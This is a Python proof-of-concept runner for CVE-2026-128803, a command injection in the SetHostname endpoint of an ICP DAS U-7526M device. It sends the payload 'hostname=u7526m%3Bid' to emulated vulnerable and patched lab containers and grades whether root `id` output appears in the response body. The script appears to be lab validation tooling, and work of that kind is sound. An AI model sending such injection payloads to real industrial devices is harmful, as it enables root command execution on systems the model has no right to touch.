#!/usr/bin/env python3
"""Run the CVE-2026-128803 exploit against a U-7526M arm and write down what it proved.

Two questions, deliberately separated because the ledger grades them separately (the rule
lab/mt-139968/poc.py states in its docstring):

  check    - send every request app/arms/<arm>.json declares, and record the status, the byte
             count and the body hash of what actually came back, next to what the arm file says
             should. A lane that prints a verdict nobody can reproduce is not evidence, and the
             store entry's verify text is generated from this file's measurements.json instead of
             being typed, because a typed verify line drifts from the code it describes.

  exploit  - grade the one request this CVE is about:

                 GET /SetHostname?hostname=u7526m%3Bid

             The advisory names the SetHostname function endpoint but prints no request, so the graded
             request comes from sethostnameapi.REFERENCE and the arm files declare its answer. What the
             bug does is put `id` in the response body, so this grades the *bytes* and not a status
             code: the emulator answers 200 on both arms and the only honest differential is the
             body.

                 # the vulnerable firmware interpolates the value into the shell line and runs it
                 {"command": "WebAllCommand.sh set_hostname u7526m;id",
                  "output": "WebAllCommand.sh: set_hostname u7526m\\nuid=0(root) gid=0(root)\\n", ...}
                 # 16.0.3.0 quotes it, so `;id` is data and the tool only sees `set_hostname u7526m;id`
                 {"command": "WebAllCommand.sh set_hostname 'u7526m;id'",
                  "output": "WebAllCommand.sh: set_hostname u7526m;id\\n", ...}

             EXPLOITED on vuln means the answer carries this image's `id` output; NOT-VULNERABLE on
             patched means the answer carries the quoted value and no `uid=` line at all. The
             expected string is not typed here: the vuln arm's is sethostnameapi.DECLARED_STDOUT["id"],
             the same string the Containerfile compares against the image's own `id` output, so a
             poc.py that grades bytes the container never printed cannot pass (the failure class
             lab/exploits/CVE-2026-155980 correction 1 and lab/exploits/CVE-2026-139968
             friction-97 record).

Options: --mode check|exploit|both, --arm vuln|patched, --target/--vuln-target/--patched-target,
--out, --dry-run (grade the arm table's declared answers without sending; the mt-144980 flag that
lets you rehearse before burning a build), --print-probes (dump the session probe list, the vnu
flag), --dump-arms (dump both arm tables), --no-measurements.

  ./poc.py --arm vuln --mode both --target http://10.20.0.226:8207
  ./poc.py --mode both                       # both arms straight from arms.tsv
"""

import argparse
import hashlib
import json
import os
import sys
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)

import gen_store_entry as GEN  # noqa: E402  the generator that owns the entry and the arm table
sethostnameapi = GEN.sethostnameapi  # the victim the containers run, imported by the generator from app/
MEASUREMENTS = os.path.join(HERE, "measurements.json")
DECEPTION_HEADER = "x-fleet-filter-deception"

# What the graded request must leave in each arm's body for a verdict to be claimed. The vuln arm's
# string is the module's declared output of `id` - the same constant the Containerfile checks
# against the image's own `id` - and the patched arm's is the injected value coming back as data,
# which is all a fix that only quotes can produce. Neither string occurs in the other arm's answer,
# so each verdict also proves the absence of the other's evidence.
EVIDENCE = {
    "vuln": sethostnameapi.DECLARED_STDOUT["id"].strip(),
    "patched": "WebAllCommand.sh: set_hostname u7526m;id",
}


def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def arm_table(arm):
    with open(os.path.join(HERE, "app", "arms", "%s.json" % arm), encoding="utf-8") as handle:
        return json.load(handle)


def dump_arms():
    """Print both arm tables, the file the runner actually grades against.

    The reason this exists: gen_store_entry.py and the Containerfile both write app/arms/*.json, and
    a pair that was regenerated after the images were built says one thing while the containers answer
    another. Printing the two tables side by side answers that question without an ssh round-trip.
    """
    tables = {}
    for arm in ("vuln", "patched"):
        table = arm_table(arm)
        tables[arm] = table
        print("# %s: app_sha256=%s entry_sha256=%s routes=%d"
              % (arm, table["app_sha256"][:16], table["entry_sha256"][:16], len(table["routes"])))
    print(json.dumps(tables, indent=1, sort_keys=True))


def target_for(arm, override=None):
    """The URL to probe for an arm: an IP from arms.tsv, never the `ff-apache02` name."""
    if override:
        return override.rstrip("/")
    row = [row for row in GEN.ARMS if row["role"] == arm][0]
    return "http://%s:%s" % (row["ip"], row["port"])


def ask(url, method, target, body=None, content_type=None, request_headers=None,
        source_address=None, timeout=10):
    """One HTTP exchange: (status, headers-lowercased, body-text).

    Content-Length is sent on every method that carries a body, including an empty one, which is what
    GET /Tools?...&body="" needs to be answered the way the arm file says: without it,
    http.client omits the header, the handler reads no body, and an arm that declares an empty body
    hashes "" while the answer was rendered from None. That off-by-nothing class is
    lab/apps/sonicwall.md's `--dump-response` fix and the reason the sender takes the body verbatim
    instead of treating "" as absent.
    """
    from http.client import HTTPConnection
    scheme, _, rest = url.partition("://")
    authority = rest.split("/", 1)[0]
    host, _, port = authority.partition(":")
    connection = HTTPConnection(host, int(port or (443 if scheme == "https" else 80)),
                                timeout=timeout,
                                source_address=(source_address, 0) if source_address else None)
    try:
        headers = {"Host": authority, "User-Agent": GEN.UA, "Accept": "*/*"}
        if body is not None or method.upper() in ("POST", "PUT", "PATCH"):
            headers["Content-Length"] = str(len(body or ""))
            if content_type:
                headers["Content-Type"] = content_type
        for name, value in (request_headers or {}).items():
            if name.lower() not in headers:
                headers[name] = value
        connection.request(method.upper(), target, body, headers)
        response = connection.getresponse()
        payload = response.read().decode("utf-8", "replace")
        got = {name.lower(): value for name, value in response.getheaders()}
        return response.status, got, payload
    finally:
        connection.close()


def check_arm(arm, url, dry_run, table):
    """Send every request the arm file declares and grade each answer against it."""
    rows, lines = [], []
    for row in table["routes"]:
        declared_status, declared_sha, declared_body = (row["status"], row["response_sha256"],
                                                         row["response_body"])
        if dry_run:
            lines.append("%-6s %-46s dry-run  declared %s sha256=%s"
                         % (row["method"], row["target"], declared_status, declared_sha[:16]))
            rows.append({"method": row["method"], "target": row["target"],
                         "status": declared_status, "sha256": declared_sha,
                         "bytes": len(declared_body.encode("utf-8")), "declared": True,
                         "deception": "", "body": declared_body})
            continue
        try:
            status, headers, payload = ask(url, row["method"], row["target"],
                                           row["body"] or None, row["content_type"] or None,
                                           row["request_headers"] or None)
        except OSError as error:
            lines.append("%-6s %-46s NO-RESPONSE (declared %s) %s"
                         % (row["method"], row["target"], declared_status, error))
            rows.append({"method": row["method"], "target": row["target"], "status": None,
                         "sha256": "", "bytes": 0, "declared": False, "deception": "",
                         "body": ""})
            continue
        got_sha = hashlib.sha256(payload.encode("utf-8")).hexdigest()
        declared = (status == declared_status) and (payload == declared_body)
        lines.append("%-6s %-46s %s %s sha256=%s%s"
                     % (row["method"], row["target"], status, len(payload.encode("utf-8")),
                        got_sha[:16], "" if declared else "  != declared %s/%s"
                        % (declared_status, declared_sha[:16])))
        rows.append({"method": row["method"], "target": row["target"], "status": status,
                     "bytes": len(payload.encode("utf-8")), "sha256": got_sha,
                     "declared": declared,
                     "deception": headers.get(DECEPTION_HEADER, ""), "body": payload})
    return rows, lines


def reference_rows(table):
    """The rows app/arms/<arm>.json declares for sethostnameapi.REFERENCE.

    Empty means the arm file does not carry the graded request at all, which is an error rather than
    a verdict: the reference request used to be a constant in poc.py, so a regeneration of the arm
    files that dropped it (lab/dlink-151073's manifest lists one such gap, the `PUT /api/users/999`
    reference missing from an arm table while poc.py still graded it) passed unnoticed.
    """
    reference = table["reference"]
    rows = [row for row in table["routes"]
            if (row["method"], row["target"]) == (reference["method"], reference["target"])]
    if not rows:
        raise SystemExit("poc.py: app/arms/%s.json declares no route for reference %s %s"
                         % (reference["method"], reference["target"], table["arm"]))
    return rows


def exploit_arm(arm, rows, table, dry_run):
    """Grade the reference request against the arm's declared answer and pick the verdict word."""
    expected = reference_rows(table)[0]
    got = [row for row in rows
           if (row["method"], row["target"]) == (expected["method"], expected["target"])][0]
    if not got["declared"]:
        return "UNEXPECTED", ("VERDICT UNEXPECTED: %s %s answered %s sha256=%s, the arm declares "
                              "%s sha256=%s" % (got["method"], got["target"], got["status"],
                                                got["sha256"][:16], expected["status"],
                                                expected["response_sha256"][:16]))
    # Checked in both modes: in dry-run `got["body"]` is the declared body, so the dry-run verdict
    # still tests the string the run claims, rather than approving any row that exists.
    if EVIDENCE[arm] not in got["body"]:
        return "UNEXPECTED", ("VERDICT UNEXPECTED: %s answered %s without %r in the body"
                              % (arm, expected["target"], EVIDENCE[arm]))
    detail = ("the arm answered %s %s with %s bytes sha256 %s%s%s, which is the %s arm's declared "
              "answer for the graded request"
              % (got["method"], got["target"], got["bytes"], got["sha256"][:16],
                 " and no x-fleet-filter-deception header" if not got["deception"]
                 else " and deception " + got["deception"],
                 "" if not dry_run else " (dry-run, nothing sent)", arm))
    verdict = "EXPLOITED" if arm == "vuln" else "NOT-VULNERABLE"
    return verdict, "VERDICT %s: %s" % (verdict, detail)


def main(argv=None):
    parser = argparse.ArgumentParser(description="ICP DAS U-7526M CVE-2026-128803 exploit runner")
    parser.add_argument("--mode", choices=["check", "exploit", "both"], default="both")
    parser.add_argument("--arm", choices=["vuln", "patched"])
    parser.add_argument("--target")
    parser.add_argument("--vuln-target")
    parser.add_argument("--patched-target")
    parser.add_argument("--out")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--no-measurements", action="store_true")
    parser.add_argument("--dump-arms", action="store_true",
                        help="print both arm tables (what this runner grades against) and exit")
    parser.add_argument("--print-probes", action="store_true",
                        help="print session-probes.json verbatim and exit (the lab/vnu-161211 flag)")
    args = parser.parse_args(argv)

    if args.dump_arms:
        dump_arms()
        return 0
    if args.print_probes:
        with open(os.path.join(HERE, "session-probes.json"), encoding="utf-8") as handle:
            sys.stdout.write(handle.read())
        return 0

    arms = [args.arm] if args.arm else ["vuln", "patched"]
    overrides = {"vuln": args.vuln_target or args.target,
                 "patched": args.patched_target or args.target}

    stamp = now_iso()
    # Two stamps from the same instant (lab/vnu-161211/poc.py's rule): the directory uses the compact
    # form every sibling lane's run dir uses (CVE-2026-128803-20270101T153000Z), because a name with
    # colons is refused by other tools; `measured_at` keeps the readable one.
    compact = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    run_id = args.out or "data/lab/poc-runs/CVE-2026-128803-%s" % compact
    run_dir = run_id if os.path.isabs(run_id) else os.path.join(REPO, run_id)
    command = " ".join([sys.executable, os.path.relpath(__file__, REPO)] + sys.argv[1:])

    os.makedirs(run_dir, exist_ok=True)
    with open(os.path.join(run_dir, "run-command.txt"), "w", encoding="utf-8") as handle:
        handle.write(command + "\n")

    results = {}
    for arm in arms:
        table = arm_table(arm)
        url = target_for(arm, overrides[arm])
        rows, lines = check_arm(arm, url, args.dry_run, table)
        if args.mode in ("check", "both"):
            with open(os.path.join(run_dir, "check-%s.txt" % arm), "w",
                      encoding="utf-8") as handle:
                handle.write("\n".join(lines) + "\n")
        if args.mode in ("exploit", "both"):
            verdict, vline = exploit_arm(arm, rows, table, args.dry_run)
            with open(os.path.join(run_dir, "exploit-%s.txt" % arm), "w",
                      encoding="utf-8") as handle:
                handle.write(vline + "\n")
        else:
            verdict = ""
        reference = table["reference"]
        results[arm] = {"image": [a["image"] for a in GEN.ARMS if a["role"] == arm][0],
                        "host": [a["host"] for a in GEN.ARMS if a["role"] == arm][0],
                        "port": [a["port"] for a in GEN.ARMS if a["role"] == arm][0],
                        "matched": sum(1 for row in rows if row["declared"]),
                        "rows": len(rows),
                        "request": "%s %s" % (reference["method"], reference["target"]),
                        "status": [row for row in rows
                                   if (row["method"], row["target"])
                                   == (reference["method"], reference["target"])][0]["status"],
                        "bytes": [row for row in rows
                                  if (row["method"], row["target"])
                                  == (reference["method"], reference["target"])][0]["bytes"],
                        "sha256": [row for row in rows
                                   if (row["method"], row["target"])
                                   == (reference["method"], reference["target"])][0]["sha256"],
                        "verdict": verdict,
                        "mismatches": [row["target"] for row in rows if not row["declared"]][:5]}
        print("arm %s: %s/%s rows matched (%s)"
              % (arm, results[arm]["matched"], results[arm]["rows"], verdict or args.mode))

    with open(os.path.join(run_dir, "arms.json"), "w", encoding="utf-8") as handle:
        json.dump({arm: arm_table(arm) for arm in arms}, handle, indent=1)
        handle.write("\n")

    if args.mode == "both" and not args.no_measurements and len(arms) == 2:
        measurements = {
            "measured_at": stamp,
            "stamp": compact,
            "run": run_id,
            "app_sha256": sethostnameapi.app_sha256(),
            "store_sha256": GEN.store_sha256(),
            "entry_sha256": GEN.entry_sha256(),
            "arms": {arm: {k: v for k, v in results[arm].items() if k != "verdict"}
                     for arm in arms},
            "verdicts": {arm: results[arm]["verdict"] for arm in arms},
        }
        if os.path.isfile(MEASUREMENTS):
            with open(MEASUREMENTS, encoding="utf-8") as handle:
                previous = json.load(handle)
            if "gateway_ab" in previous:
                measurements["gateway_ab"] = previous["gateway_ab"]
        with open(MEASUREMENTS, "w", encoding="utf-8") as handle:
            json.dump(measurements, handle, indent=1)
            handle.write("\n")
        print("wrote %s" % MEASUREMENTS)
    return 0


if __name__ == "__main__":
    sys.exit(main())
